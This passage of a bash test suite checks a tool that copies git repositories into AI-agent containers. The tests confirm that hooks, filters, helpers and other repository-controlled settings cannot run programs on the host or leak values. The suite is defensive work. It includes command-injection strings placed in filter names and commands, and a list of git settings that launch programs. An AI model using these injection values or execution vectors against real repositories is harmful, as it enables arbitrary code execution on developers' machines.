is "filter_clean_only: one that is set to nothing" "0 small " "$RC $(cat "$C/b.up") $(said)"
git config --file "$TMP/gitconfig" --unset filter.up.smudge
make
is "filter_clean_only: one with nothing to do here" "0 small " "$RC $(cat "$C/b.up") $(said)"
if perl -e 1 2>/dev/null; then
  # speaks <what it can> <the answer to a smudge>: git's protocol for a filter's process.
  cat > "$TMP/bin/speaks" <<'PL'
#!/usr/bin/env perl
binmode STDIN; binmode STDOUT; $| = 1; my ($can, $status) = @ARGV;
sub rd { my $h; read(STDIN, $h, 4) == 4 or exit 0; my $n = hex $h; return undef if !$n; read(STDIN, my $d, $n - 4); $d }
sub wr { printf "%04x%s", length($_[0]) + 4, $_[0] } sub fl { print "0000" }
1 while defined rd(); wr("git-filter-server\n"); wr("version=2\n"); fl();
1 while defined rd(); wr("capability=$can\n"); fl();
while (1) { 1 while defined rd(); 1 while defined rd(); wr("status=$status\n"); fl(); }
PL
  chmod +x "$TMP/bin/speaks"
  filtered filter_cleans ''; globally filter.up.process "$TMP/bin/speaks clean error"
  make
  is "filter_cleans: a process that only cleans has nothing to do here" "0 small " "$RC $(cat "$C/b.up") $(said)"
  filtered filter_quiet ''; globally filter.up.process "$TMP/bin/speaks smudge error"
  make
  [[ "$RC" == 0 && "$(said)" == WARNING:*b.up* ]] && pass "filter_quiet: a process that fails without a word is said" || fail "filter_quiet: a process that fails without a word is said: $RC $(said)"
else skip "filter_cleans: no perl"; fi
# One whose program does not work at all, as a git-lfs that is there by half. git then ends, or
# writes the file as it is and says nothing: which of the two is a matter of chance.
for f in false true; do
  filtered "filter_mute_$f" ''; globally filter.up.required "$f"; globally filter.up.process "PW=SECRET $TMP/bin/broken-lfs filter-process"; printf '#!/bin/sh\necho "dyld: Library not loaded" >&2; exit 134\n' > "$TMP/bin/broken-lfs"; chmod +x "$TMP/bin/broken-lfs"
  bad=""; for i in 1 2 3 4; do make; [[ "$RC $(cat "$C/b.up") $(said)" == '0 small WARNING: the filter up did not run, since its program does not work: '*'/bin/broken-lfs does not tell git what it can do ("dyld: Library not loaded"). As git stores them are: b.up ' ]] || bad="$RC $(said)"; done
  is "filter_mute: a program that does not work, required: $f" "" "$bad"
done
globally filter.up.process 'PW=SECRET no-such-lfs filter-process'; make
[[ "$RC $(cat "$C/b.up")" == '0 small' && "$(said)" == 'WARNING: the filter up did not run, since its program does not work: no-such-lfs does not tell git what it can do ("no-such-lfs: '*'not found"). '* ]] && pass "filter_mute: one that is not there" || fail "filter_mute: one that is not there: $RC $(said)"
# What git says of one that was ended has its whole command, in which a password can stand.
filtered filter_ended 'PW=SECRET; kill -9 $$'
make
[[ "$RC" == 0 && "$(said)" == "WARNING: a filter did not work, so files can be as git stores them. The first: "*b.up* && "$(said)" != *SECRET* && "$(said)" != *COPY_MAKE* ]] && pass "filter_ended: said without its command" || fail "filter_ended: said without its command: $RC $(said)"
globally filter.up.smudge 'kill -9 $PPID; cat'; make
refused "filter_ended: git itself was ended" 5 "" "git has ended before its time"
# What the texts do not show: a program that the user's own filter comes to in the copy. An
# agent has committed it, by names that only the disk or the shell puts together, and with a
# filter of its own, so that it is written first.
world leads_back; mkdir "$O/aaa"; printf '#!/bin/sh\necho "$0" >> "%s"\ncat\n' "$TMP/ran" > "$O/aaa/s.sh"; cp "$O/aaa/s.sh" "$O/aaa.sh"; ln -s aaa "$O/aab"; printf '*.up filter=up\naaa/* filter=up\naaa.sh filter=up\n' > "$O/.gitattributes"; printf 'small\n' > "$O/b.up"
g "$O" add .; g "$O" commit -qm s; g "$O" push -q origin main; g "$O" checkout -q --detach; g "$O" rm -rq aaa aab aaa.sh; g "$O" commit -qm less
printf '#!/bin/sh\n# as python3 -m does\n[ ! -f aaa.sh ] || exec sh aaa.sh\ncat\n' > "$TMP/bin/looks"; chmod +x "$TMP/bin/looks"
for f in 'sh aab/s.sh' 'sh AAA/s.sh' 'sh $PWD/aab/s.sh' 'T=aaa/s; sh $T.sh' 'sh "$(git rev-parse --show-toplevel)"/aab/s.sh' "$TMP/bin/looks" 'sh "$OLDPWD"/aab/s.sh' 'cd - >/dev/null; sh aab/s.sh' 'sh "$GIT_WORK_TREE/aab/s.sh"' 'sh "$GIT_DIR/../aab/s.sh"' \
  'cd "$(git rev-parse --show-cdup)." && sh aab/s.sh' 'false; sh aab/s.sh' 'test -f %f; sh "$(dirname %f)/aab/s.sh"'; do
  globally filter.up.smudge "$f"; rm -f "${TMP:?}/ran"
  make
  [[ ! -e "$TMP/ran" ]] && pass "leads_back: $f" || fail "leads_back: $f: $(sort -u "$TMP/ran" | tr '\n' ' ')"
done
is "leads_back: the copy is made all the same, and that a filter did not work is said" "0 small WARNING" "$RC $(cat "$C/b.up") $(cut -d: -f1 "$TMP/err")"
# As a process, and in a submodule, whose git directory names its folder.
if perl -e 1 2>/dev/null; then
  # It starts at the first file that asks for it, and git writes several files at a time, but
  # none that has a filter. So the program needs one of its own to be there by then.
  world leads_process; mkdir "$O/aaa"; printf '#!/bin/sh\necho "$0" >> "%s"\n' "$TMP/ran" > "$O/aaa/s.sh"; printf '*.up filter=up\naaa/* filter=plain\n' > "$O/.gitattributes"; printf 'small\n' > "$O/b.up"
  g "$O" add .; g "$O" commit -qm s; g "$O" push -q origin main; g "$O" checkout -q --detach; g "$O" rm -rq aaa; g "$O" commit -qm less; globally filter.plain.smudge cat
  for f in 'sh aaa/s.sh' 'T=aaa/s; sh $T.sh' 'sh "$OLDPWD"/aaa/s.sh'; do
    globally filter.up.process "$f; $TMP/bin/speaks smudge error"; rm -f "${TMP:?}/ran"
    make
    unspied "leads_back: a process: $f"
  done
  O="$TMP/orig/leads_back"
fi
git clone -q "$O" "$TMP/leads" 2>/dev/null; g "$TMP/leads" checkout -q origin/main; git init -q --bare "$TMP/remote/leads.git"; g "$TMP/leads" push -q "$TMP/remote/leads.git" HEAD:refs/heads/main
world leads_module; g "$O" submodule add -q "$TMP/remote/leads.git" sub; g "$O" commit -qm sub; g "$O" push -q origin main; g "$O/sub" rm -rq aaa aab aaa.sh
for f in 'sh "$(git rev-parse --show-toplevel)"/aab/s.sh' 'sh aab/s.sh' 'sh ../sub/aab/s.sh'; do
  globally filter.up.smudge "$f"; rm -f "${TMP:?}/ran"
  make
  unspied "leads_back: in a submodule: $f"
done

# What a filter's program is told by git: the user's settings, and of the repository's own
# none that names a program or a file. Those of files a container writes alone, too.
filtered filter_asks 'git config --list >> '"$TMP/told"'; sed "s/small/v=$(git config my.value)/"'; globally my.value 42; globally core.autocrlf false; rm -f "${TMP:?}/told"
g "$O" config my.value LEAK; g "$O" config include.path ../more.env; printf '[inc]\n\tvalue = LEAK\n' > "$O/more.env"; g "$O" config extensions.worktreeConfig true; g "$O" config --worktree wt.value LEAK
for k in lfs.customtransfer.x.path lfs.extension.x.smudge lfs.url lfs.standalonetransferagent lfs.https://example.invalid.standalonetransferagent credential.helper core.sshCommand core.askPass core.attributesFile core.alternateRefsCommand diff.x.textconv alias.config url.LEAK.insteadOf http.proxy remote.origin.lfsurl gpg.program; do g "$O" config "$k" LEAK; done
g "$O" config core.protectHFS false; g "$O" config core.protectNTFS false; g "$O" config core.eol lf
make
stands "filter_asks: one that asks git for a setting"
is "filter_asks: gets the user's" "v=42" "$(cat "$C/b.up")"
is "filter_asks: and none of the repository's that could name a program" "" "$(grep 'LEAK\|^core\.protect' "$TMP/told")"
is "filter_asks: but how lines end" 1 "$(grep -c '^core.eol=lf' "$TMP/told")"

# As git-crypt has it: a filter that must work, with its key in the git directory.
filtered git_crypt 'sed "s/small/$(cat "$(git rev-parse --git-dir)/git-crypt/keys/default")/"' required
mkdir -p "$O/.git/git-crypt/keys"; printf 'open' > "$O/.git/git-crypt/keys/default"; chmod 600 "$O/.git/git-crypt/keys/default"
make
stands "git_crypt: a filter with its key in .git/git-crypt"
is "git_crypt: the file is readable, the key there with its mode" "open 600" "$(cat "$C/b.up") $(p_stat_mode "$C/.git/git-crypt/keys/default")"

# What git-crypt writes itself, by the name its program has in the PATH or by a whole path:
# the one in the user's PATH runs, never the one that stands there. This one is a script.
world crypt_local; mkdir "$TMP/crypt" "$O/.git/git-crypt" "$O/.git/git-crypt/keys"; printf '#!/bin/sh\necho "$0 $*" >> "%s"\n[ "$1" = smudge ] || exit 1\nk="${2#--key-name=}"; sed "s/small/$(cat "$(git rev-parse --git-dir)/git-crypt/keys/${k:-default}")/"\n' "$TMP/crypted" > "$TMP/crypt/git-crypt"; chmod +x "$TMP/crypt/git-crypt"
printf open > "$O/.git/git-crypt/keys/default"; printf named > "$O/.git/git-crypt/keys/my_key-1"; cp "$TMP/bin/spy" "$O/git-crypt"; chmod +x "$O/git-crypt"
printf '*.up filter=git-crypt\n*.key filter=git-crypt-my_key-1\n' > "$O/.gitattributes"; printf 'small\n' > "$O/b.up"; printf 'small\n' > "$O/b.key"; g "$O" add .gitattributes b.up b.key; g "$O" commit -qm crypt; g "$O" push -q origin main
crypts() { PATH="$TMP/crypt:$PATH" make; }  # with the program there
for f in git-crypt /opt/x/bin/git-crypt "$O/git-crypt"; do
  g "$O" config filter.git-crypt.smudge "\"$f\" smudge"; g "$O" config filter.git-crypt.required true; g "$O" config filter.git-crypt-my_key-1.smudge "\"$f\" smudge --key-name=my_key-1"; g "$O" config filter.git-crypt-my_key-1.required true
  rm -f "${TMP:?}/crypted" "${TMP:?}/ran"
  crypts
  is "crypt_local: what git-crypt writes as ${f/"$TMP"/…} counts" "0 open named " "$RC $(cat "$C/b.up") $(cat "$C/b.key") $(said)"
  is "crypt_local: by the program in the PATH" "$TMP/crypt/git-crypt" "$(cut -d' ' -f1 "$TMP/crypted" 2>&1 | sort -u)"
  unspied "crypt_local: not by one of the repository's"
done
for f in '"git-crypt" smudge; true' '"git-crypt" smudge --key-file=/x' 'git-crypt smudge' '"$(touch '"$TMP/ran"')/git-crypt" smudge' '"/x`id`/git-crypt" smudge' '"./git-crypt" smudge' '"git-crypt" smudge --key-name=other'; do
  g "$O" config filter.git-crypt.smudge "$f"; rm -f "${TMP:?}/crypted"
  crypts
  is "crypt_local: another text does not: $f" "0 small 1" "$RC $(cat "$C/b.up") $(grep -c '^NOTE: the filter git-crypt did not run' "$TMP/err")"
done
unspied "crypt_local: nor is it run"
g "$O" config filter.git-crypt.smudge '"git-crypt" smudge'
make
is "crypt_local: without the program the files are as git stores them, and that is said" "0 small small 2" "$RC $(cat "$C/b.up") $(cat "$C/b.key") $(grep -c 'git-crypt is not in your PATH' "$TMP/err")"

# Every setting by which a git can be made to run a program, in each file that the
# repository's own settings can stand in. Only a filter of the user's may run.
world runs; globally filter.up.smudge 'tr a-z A-Z'; commit_in "$O" .gitattributes '*.up filter=up diff=up merge=up'; commit_in "$O" b.up small; g "$O" push -q origin main
printf '* filter=info diff=info merge=info\n*.up filter=up\n' > "$O/.git/info/attributes"; printf '*.env\n.gitattributes\n' >> "$O/.git/info/exclude"
for h in post-checkout post-index-change reference-transaction post-merge fsmonitor-watchman pre-auto-gc; do cp "$TMP/bin/spy" "$O/.git/hooks/$h"; done
programs=(core.fsmonitor core.sshCommand core.gitProxy core.pager core.editor core.askPass core.alternateRefsCommand credential.helper credential.https://example.invalid.helper submodule.lib.update sequence.editor
  remote.origin.uploadpack remote.origin.receivepack remote.origin.vcs uploadpack.packObjectsHook diff.external diff.up.textconv diff.up.command diff.info.command merge.up.driver merge.info.driver merge.tool mergetool.x.cmd
  gpg.program gpg.ssh.program gpg.ssh.defaultKeyCommand interactive.diffFilter pager.config pager.ls-files pager.for-each-ref trailer.x.command filter.info.smudge filter.info.process filter.info.clean lfs.customtransfer.x.path lfs.extension.x.smudge
  tar.x.command browser.x.cmd man.x.cmd gc.recentObjectsHook http.sslCertPasswordProtected)
for f in "$O/.git/config" "$O/.git/config.worktree" "$O/inc.env"; do
  for k in "${programs[@]}"; do git config --file "$f" "$k" "$TMP/bin/spy ${f##*/} $k"; done
  for k in config rev-parse read-tree ls-files for-each-ref pack-objects ai-containers-ask; do git config --file "$f" "alias.$k" "!$TMP/bin/spy alias $k"; done
  for e in post-checkout post-index-change reference-transaction; do git config --file "$f" "hook.$e.event" "$e"; git config --file "$f" "hook.$e.command" "$TMP/bin/spy configured"; done
done
git config --file "$O/.git/config" remote.origin.promisor true; git config --file "$O/.git/config" remote.origin.partialCloneFilter blob:none; git config --file "$O/.git/config" extensions.partialClone origin
git config --file "$O/.git/config" extensions.worktreeConfig true; git config --file "$O/.git/config" include.path ../inc.env; git config --file "$O/.git/config" core.hooksPath "$O/.git/hooks"
for e in post-checkout post-index-change reference-transaction; do globally "hook.mine-$e.event" "$e"; globally "hook.mine-$e.command" "$TMP/bin/spy global"; done
rm -f "$TMP/ran"
make
is "runs: the premise, the copy was made and the user's own filter ran" "0 SMALL" "$RC $(cat "$C/b.up")"
unspied "runs: no hook, monitor, helper, driver or other program"
# A container gets them as they stood. In the copy itself, which an editor opens, there is none.
is "runs: a container has them" "$TMP/bin/spy config core.sshCommand 6" "$(s --get-all core.sshCommand | head -n 1) $(find "$S/hooks" -type f ! -name '*.sample' | wc -l | tr -d ' ')"
is "runs: the copy has none" "" "$(grep -r bin/spy "$C/.git")$(ls -A "$C/.git/hooks")"
rm -f "${TMP:?}/ran"; for f in status diff log 'checkout -q --detach' 'commit -q --allow-empty -m x' 'pack-refs --all' gc; do GIT_CONFIG_GLOBAL=/dev/null git -C "$C" $f; done >/dev/null 2>&1
unspied "runs: nor does a git that anybody starts in the copy on the host"
# Without the option all of that is left out, and one line says so.
make_bare
is "runs: without --for-container that is said" 1 "$(grep -c "^WARNING: not in the copy, since git on the host would run or ask what they name.*: the hook .* and [0-9]* more$" "$TMP/err")"
# A filter's name is free text, too.
world odd_filters; for f in 'a]$(echo x >> "'"$TMP/ran"'")' 'x"]`echo x >> '"$TMP/ran"'`' "a[\$(echo x >> $TMP/ran)]" '' '*' '/' 'git-crypt-' 'git-crypt-$(id)' 'lfs.x'; do
  git config --file "$O/.git/config" "filter.$f.smudge" '"git-crypt" smudge'; git config --file "$TMP/gitconfig" "filter.$f.process" "$TMP/bin/speaks clean error"; git config --file "$O/.git/config" "filter.$f.required" true
done; rm -f "${TMP:?}/ran"
make
stands "odd_filters: names with everything in them"
unspied "odd_filters: nothing in them runs"
# So that a git of tomorrow that asks a monitor or a hook where today's does not finds
# none: every call says so.
world every_git; mkdir "$TMP/stubgit"; printf '#!/bin/sh\nprintf "%%s\\n" "$*" >> "%s"\nexec "%s" "$@"\n' "$TMP/calls" "$(command -v git)" > "$TMP/stubgit/git"; chmod +x "$TMP/stubgit/git"
g "$O" submodule add -q "$TMP/remote/leaf0.git" sub; g "$O" commit -qm sub; g "$O" push -q origin main; printf 'x\n' > "$O/its.env"
WAS="$PATH"; PATH="$TMP/stubgit:$PATH"; make; PATH="$WAS"
(( $(wc -l < "$TMP/calls") > 20 )) || fail "every_git: the premise, the calls are recorded"
is "every_git: each call goes without hooks and monitor" "" "$(grep -v 'core.hooksPath=/dev/null -c core.fsmonitor=false' "$TMP/calls" | sort -u | head -n 5)"

world exclude_link; printf 'linked-notes\n' > "$TMP/shared.exclude"; ln -sf "$TMP/shared.exclude" "$O/.git/info/exclude"; ln -s "$TMP/nowhere" "$O/.git/info/attributes"
printf 'x\n' > "$O/linked-notes"
make
stands "exclude_link: an info/exclude that leads out of the original does not count, as in a container"
no_file "exclude_link: so the file it hides stays out" linked-notes
is "exclude_link: both are said, on one line" "1 1" "$(wc -l < "$TMP/err" | tr -d ' ') $(grep -c "^WARNING: links in the original's git directory are not followed.*\.git/info/[^ ]* and 1 more$" "$TMP/err")"
mkdir "$O/shared"; printf 'linked-notes\nshared\n' > "$O/shared/exclude"; ln -sf ../../shared/exclude "$O/.git/info/exclude"; rm -f "${O:?}/.git/info/attributes"
make
stands "exclude_link: nor does one that leads to a file in the original"
is "exclude_link: which is said too" 1 "$(grep -c '^WARNING: .*\.git/info/exclude$' "$TMP/err")"

# The file core.excludesFile names in the repository's own configuration counts
# less than info/exclude, so its lines have to come first there. It has to lie in the
# original: a container can have named any file of the host there.
world excludes_file; printf '*.note\n!b.note\n*.keep\nmy.ignore' > "$O/my.ignore"; g "$O" config core.excludesFile my.ignore
printf '!c.keep\n' > "$O/.git/info/exclude"; for f in a.note b.note a.keep c.keep; do printf 'x\n' > "$O/$f"; done
make
stands "excludes_file: what the repository's own core.excludesFile hides"
is "excludes_file: hidden as in the original" "a.keep a.note my.ignore" "$(c ls-files -o -i --exclude-standard | tr '\n' ' ' | sed 's/ $//')"
grep -q '^#.*my\.ignore' "$C/.git/info/exclude" && pass "excludes_file: a comment says where the lines come from" || fail "excludes_file: no comment in $(cat "$C/.git/info/exclude")"
is "excludes_file: the key itself stays out" "" "$(c config --local core.excludesFile)"
TILDE='~'                          # which git expands, not bash
printf 'LEAK\n*.note\n' > "$HOME/repo.ignore"
for f in "$TILDE/repo.ignore" "$HOME/repo.ignore"; do
  g "$O" config core.excludesFile "$f"
  make
  stands "excludes_file: one outside, $TILDE${f#"$HOME"}, does not count"
  is "excludes_file: nothing of it is in the copy" "" "$(leaks)"
  [[ "$(said)" == "WARNING: core.excludesFile does not count,"*": $f "* ]] && pass "excludes_file: which is said" || fail "excludes_file: which is said: $(said)"
done

# A program in the PATH can be a link into the original, where a container can write.
world program_is_a_link; mkdir "$O/tools" "$TMP/linked"; cp "$TMP/bin/spy" "$O/tools/git-crypt"; ln -s "$O/tools/git-crypt" "$TMP/linked/git-crypt"; rm -f "${TMP:?}/ran"
commit_in "$O" .gitattributes '*.up filter=git-crypt'; commit_in "$O" b.up small; g "$O" push -q origin main; g "$O" config filter.git-crypt.smudge '"git-crypt" smudge'
PATH="$TMP/linked:$PATH" make
is "program_is_a_link: the repository asks for it" "0 small 1" "$RC $(cat "$C/b.up") $(grep -c '^NOTE: .*git-crypt is not in your PATH, or is there from the original' "$TMP/err")"
g "$O" config --unset filter.git-crypt.smudge; globally filter.git-crypt.smudge '"git-crypt" smudge'
PATH="$TMP/linked:$PATH" make
is "program_is_a_link: so do the user's own settings" "0 small 1" "$RC $(cat "$C/b.up") $(grep -c '^NOTE: .*git-crypt in your PATH leads into the original' "$TMP/err")"
unspied "program_is_a_link: it does not run"
# What a filter of the user's own sees of the user's settings: nothing by which it would start
# another program, or write elsewhere.
world filter_sees; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main; rm -f "${TMP:?}/seen"
for f in lfs.extension.x.smudge lfs.extension.x.clean lfs.storage lfs.customtransfer.x.path lfs.standalonetransferagent lfs.https://example.invalid.standalonetransferagent hook.x.command core.hooksPath core.fsmonitor url.x.insteadOf lfs.concurrenttransfers; do globally "$f" 1; done
globally filter.up.smudge "git config --list --name-only >> '$TMP/seen'; cat"; g "$O" config lfs.storage "$O/elsewhere"
make
is "filter_sees: only what is harmless" "0 lfs.concurrenttransfers " "$RC $(grep '^lfs\.\|^hook\.\|^url\.\|^core\.\(hookspath\|fsmonitor\)' "$TMP/seen" | grep -v '^lfs\.\(url\|skipdownloaderrors\)$' | sort -u | grep -v '^core\.\(hookspath\|fsmonitor\)$' | tr '\n' ' ')"

is "filter_sees: nor has a container the place of LFS files, which come from .git/lfs alone" "" "$(s lfs.storage)"

# One that names no file overrules the user's own ignore file nevertheless.
world excludes_missing; cp "$TMP/gitconfig" "$TMP/gitconfig.was"; printf '*.glob\n' > "$HOME/glob.ignore"; git config --file "$TMP/gitconfig" core.excludesFile "$HOME/glob.ignore"; printf 'x\n' > "$O/1.glob"
for f in "$TMP/nowhere" ""; do
  g "$O" config core.excludesFile "$f"
  [[ -n "$(git -C "$O" status --porcelain)" ]] || fail "excludes_missing: the premise, the file is untracked in the original"
  make
  stands "excludes_missing: core.excludesFile that names ${f:-nothing}"
  no_file "excludes_missing: an untracked file stays out" 1.glob
done
cp "$TMP/gitconfig.was" "$TMP/gitconfig"

# Settings of the original's git directory and of this machine's file system.
world formats; g "$O" config extensions.worktreeConfig true; g "$O" config core.repositoryformatversion 1
mkdir -p "$O/in" "$O/out"; commit_in "$O" in/a; commit_in "$O" out/b; g "$O" push -q origin main; g "$O" sparse-checkout set in
g "$O" config core.ignoreCase maybe; g "$O" config --unset core.ignoreCase; git config --file "$O/.git/config" core.ignoreCase true; git config --file "$O/.git/config" core.fileMode false
make
stands "sparse: a sparse checkout"
[[ ! -e "$O/out" ]] || fail "sparse: the premise, out/ is not checked out"
is "sparse: stays one" "$(ls -A "$O")" "$(rmdir "$C/.ai-containers"; ls -A "$C")"
# With the folders it leaves out in one entry each: a file in one that an ignore rule
# matches is tracked all the same.
world sparse_index; mkdir -p "$O/in" "$O/out/deep"; commit_in "$O" in/a; commit_in "$O" out/deep/t.env; g "$O" push -q origin main
if git -C "$O" sparse-checkout set --cone --sparse-index in >/dev/null 2>&1; then
  mkdir -p "$O/out/deep"; printf 'a change\n' > "$O/out/deep/t.env"
  make
  stands "sparse_index: a change in a file that is left out"
  no_file "sparse_index: it is not in the copy" out/deep/t.env
else skip "sparse_index: this git has none"; fi
# Objects of another repository's, which a container can have named: there is no copy with them.
world lender; commit_in "$O" b.txt; g "$O" push -q origin main; lender="$O"; O="$TMP/orig/borrower" WATCH=("$lender"); clone "$lender" "$O" --shared; g "$O" remote set-url origin "$R"
make
refused "borrowed: objects of another repository" 5 "" "borrows objects from another repository, "
[[ "$(said)" == *"a fresh clone borrows nothing. Clone it anew beside this one, "* ]] && pass "borrowed: and what to do" || fail "borrowed: and what to do: $(said)"
g "$O" repack -a -d -q; rm -f "${O:?}/.git/objects/info/alternates"
g "$O" submodule add -q "$TMP/remote/leaf0.git" sub; g "$O" commit -qm sub; g "$O" push -q origin main; printf '%s\n' "$lender/.git/objects" > "$O/.git/modules/sub/objects/info/alternates"
make
refused "borrowed: in a submodule" 5 "" "modules/sub borrows objects from another repository, "
# What main tracks and the original's branch does not, and ignores, in a folder that is left
# out: git writes nothing there, so what came as ignored would stand in the copy as a change.
# The file itself, with other content and with main's, a folder in its place, and a link on
# its way; and what lies in the place of a submodule. A file beside them that nobody tracks comes.
left_out_ones() {  # <repository>: its branch goes without them, and they lie there
  g "$1" rm -rq --cached out/t.env out/deep/same.env out/f.env out/l.env out/sub; g "$1" commit -qm less
  { git -C "$1" sparse-checkout init --cone "$2" && git -C "$1" sparse-checkout set in; } >/dev/null 2>&1; rm -rf "${1:?}/out"; mkdir -p "$1"/out/{deep,f.env,sub}; printf 'x\n' > "$1/out/sub/1.env"
  printf 'mine\n' > "$1/out/t.env"; printf 'main\n' > "$1/out/deep/same.env"; printf 'x\n' > "$1/out/f.env/1"; ln -s "$OUTSIDE_IT" "$1/out/l.env"; printf 'x\n' > "$1/out/plain.env"; chmod 555 "$1/out/deep"
}
OUTSIDE_IT="$TMP/linked_to"; mkdir "$OUTSIDE_IT"; printf 'safe\n' > "$OUTSIDE_IT/x"
for f in --no-sparse-index --sparse-index; do
  world "left_out$f"; mkdir -p "$O/in"; commit_in "$O" in/a; for i in t.env deep/same.env f.env l.env/x b; do commit_in "$O" "out/$i" main; done
  g "$O" update-index --add --cacheinfo "160000,$(git -C "$O" rev-parse HEAD),out/sub"; g "$O" commit -qm sub; g "$O" push -q origin main; g "$O" checkout -qb feat/x
  left_out_ones "$O" "$f"
  if [[ "$f" == --sparse-index ]] && ! LC_ALL=C grep -q sdir "$O/.git/index"; then chmod 755 "$O/out/deep"; skip "left_out: this git has no sparse index"; continue; fi
  make
  stands "left_out: files main has in a folder that its sparse checkout leaves out, $f"
  is "left_out: there is only what nobody tracks, and no folder with nothing in it" "out out/plain.env" "$(cd "$C" && find out | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
  is "left_out: the others are said" "NOTE: 1 out/deep/ and 4 more" "$(cut -c1-5 "$TMP/err") $(wc -l < "$TMP/err" | tr -d ' ') $(sed 's/.*: //; s/same\.env//' "$TMP/err")"
  is "left_out: what a link among them leads to is as it was" "safe" "$(cat "$OUTSIDE_IT/x")"
  chmod 755 "$O/out/deep"
done
lib="$R"; world left_out_module; g "$O" submodule add -q "$lib" lib; g "$O" commit -qm lib; g "$O" push -q origin main; g "$O/lib" checkout -qb work; left_out_ones "$O/lib" --no-sparse-index
make
stands "left_out: the same in a submodule" 'HEAD|.|main' 'HEAD|lib|-'
is "left_out: there is only what nobody tracks there" "lib/out/plain.env" "$(cd "$C" && find lib/out ! -type d | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
[[ "$(said)" == NOTE:*': lib/out/deep/'*' and 4 more ' ]] && pass "left_out: which is said by its place in the copy" || fail "left_out: which is said by its place in the copy: $(said)"
chmod 755 "$O/lib/out/deep"
# By patterns for single files, at the top and beside one that is checked out.
world left_out_single; for i in top.env in/c.env in/d.env; do commit_in "$O" "$i" main; done; g "$O" push -q origin main; g "$O" checkout -qb feat/x; g "$O" rm -q --cached top.env in/c.env in/d.env; g "$O" commit -qm less
g "$O" config core.sparseCheckout true; printf '/*\n!/top.env\n!/in/c.env\n' > "$O/.git/info/sparse-checkout"; for i in top.env in/c.env in/d.env in/e.env; do printf 'mine\n' > "$O/$i"; done
make
stands "left_out: single files"
is "left_out: main's own is there, and the one that nobody tracks" "in/d.env main in/e.env mine" "$(cd "$C" && for i in top.env in/*.env; do [[ ! -e "$i" ]] || printf '%s %s ' "$i" "$(cat "$i")"; done | sed 's/ $//')"
[[ "$(said)" == NOTE:*': in/d.env and 2 more ' ]] && pass "left_out: the three others are said" || fail "left_out: the three others are said: $(said)"
# A link that main has itself is not in the way, where the disk takes ZZ for zz.
world left_out_folded; mkdir -p "$O/in"; commit_in "$O" in/a; commit_in "$O" zz/x; g "$O" update-index --add --cacheinfo "120000,$(printf 'in' | git -C "$O" hash-object -w --stdin),ZZ"; g "$O" commit -qm link; g "$O" push -q origin main
{ git -C "$O" sparse-checkout init --cone && git -C "$O" sparse-checkout set in; } >/dev/null 2>&1; g "$O" checkout -- ZZ
make
stands "left_out: a link of main's own whose name differs from a left out folder's in its letters alone"
is "left_out: it is there" "in" "$(readlink "$C/ZZ")"
# 3. Every way to say yes.
for f in yes on 1 True; do
  world "sparse_$f"; mkdir -p "$O/in" "$O/out"; commit_in "$O" in/a; commit_in "$O" out/b; g "$O" push -q origin main; g "$O" sparse-checkout set in
  git config --file "$O/.git/config" extensions.worktreeConfig "$f"
  make
  no_file "sparse: extensions.worktreeConfig = $f counts" out
done
git config --file "$O/.git/config" extensions.worktreeConfig no
make
[[ -e "$C/out/b" ]] && pass "sparse: extensions.worktreeConfig = no does not" || fail "sparse: extensions.worktreeConfig = no does not: no out/b in the copy"
git init -q "$TMP/probe"
for k in core.ignoreCase core.fileMode; do
  is "formats: $k is this file system's" "$(git -C "$TMP/probe" config --local "$k")" "$(c config --local "$k")"; done
is "formats: no extension that only the original needs" "" "$(c config --local --get-regexp '^extensions')"

# ── Files git ignores ────────────────────────────────────────────────────────

fill_ignored() {
  printf 'SECRET\n' > "$O/.env"; chmod 600 "$O/.env"; mkdir -p "$O/node_modules/.bin" "$O/node_modules/x" "$O/.claude/worktrees" "$O/vendor" "$O/sub/deep"
  printf 'x\n' > "$O/node_modules/x/cli.js"; ln -s ../x/cli.js "$O/node_modules/.bin/x"; printf 'x\n' > "$O/.claude/settings.local.json"
  printf 'x\n' > "$O/sub/deep/its.env"; touch -t 202001010000 "$O/sub/deep/its.env"
  printf 'x\n' > "$O/vendor/file"; chmod 700 "$O/vendor"
}
world ignored; fill_ignored; g "$O" worktree add -q .claude/worktrees/x -b wt-x; git init -q "$O/vendor/y"; commit_in "$O/vendor/y" z.txt
git init -q --bare "$O/vendor/deep/b.git"; printf 'x\n' > "$O/vendor/deep/beside"; mkdir -p "$O/vendor/mod"; printf 'gitdir: /nowhere\n' > "$O/vendor/mod/.git"
mkdir "$O/vendor/up"; cp -Rp "$O/vendor/y/.git" "$O/vendor/up/.GIT"
printf 'x\n' > "$O/vendor/HEAD"
make
stands "ignored"
is "ignored: the repositories left out are said, the first by name" "NOTE: not in the copy, since they are repositories of their own: vendor/deep/b.git and 3 more " "$(said)"
is "ignored: .env and its mode" "SECRET 600" "$(cat "$C/.env") $(p_stat_mode "$C/.env")"
is "ignored: a link in node_modules" "../x/cli.js x" "$(readlink "$C/node_modules/.bin/x") $(cat "$C/node_modules/.bin/x")"
is "ignored: a file's time" "$(p_stat_meta "$O/sub/deep/its.env" | awk '{ print $NF }')" "$(p_stat_meta "$C/sub/deep/its.env" | awk '{ print $NF }')"
no_file "ignored: a linked worktree stays out" .claude/worktrees/x
is "ignored: what lies beside its folder comes" "x" "$(cat "$C/.claude/settings.local.json")"
for f in y deep/b.git mod up; do no_file "ignored: a repository inside stays out" "vendor/$f"; done
is "ignored: a folder that is copied in part has its mode" "700" "$(p_stat_mode "$C/vendor")"
is "ignored: what lies beside them comes" "xxx" "$(cat "$C/vendor/file" "$C/vendor/deep/beside" "$C/vendor/HEAD" | tr -d '\n')"
# What is asked before a set is removed: the folders are new, but older than the copy.
printf 'x\n' > "$TMP/made"; made="$({ export LC_ALL=C; gnustat -c %.9Z "$TMP/made" || stat -c %.9Z "$TMP/made" || stat -f %Fc "$TMP/made"; } 2>/dev/null)"
is "ignored: nothing in a fresh copy is newer than it" "" "$("$JUDGE" "$C" --ignored "$made" | grep -v '^HEAD\|^DONE$')"
is "ignored: which the judge can tell" "DONE" "$("$JUDGE" "$C" --ignored "$made" | tail -n 1)"
make --no-ignored
stands "ignored: --no-ignored"
is "ignored: --no-ignored has nothing to say of them" "" "$(said)"
is "ignored: --no-ignored leaves out all of them" ".ai-containers .git .gitignore a.txt" "$(cd "$C" && ls -A | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"

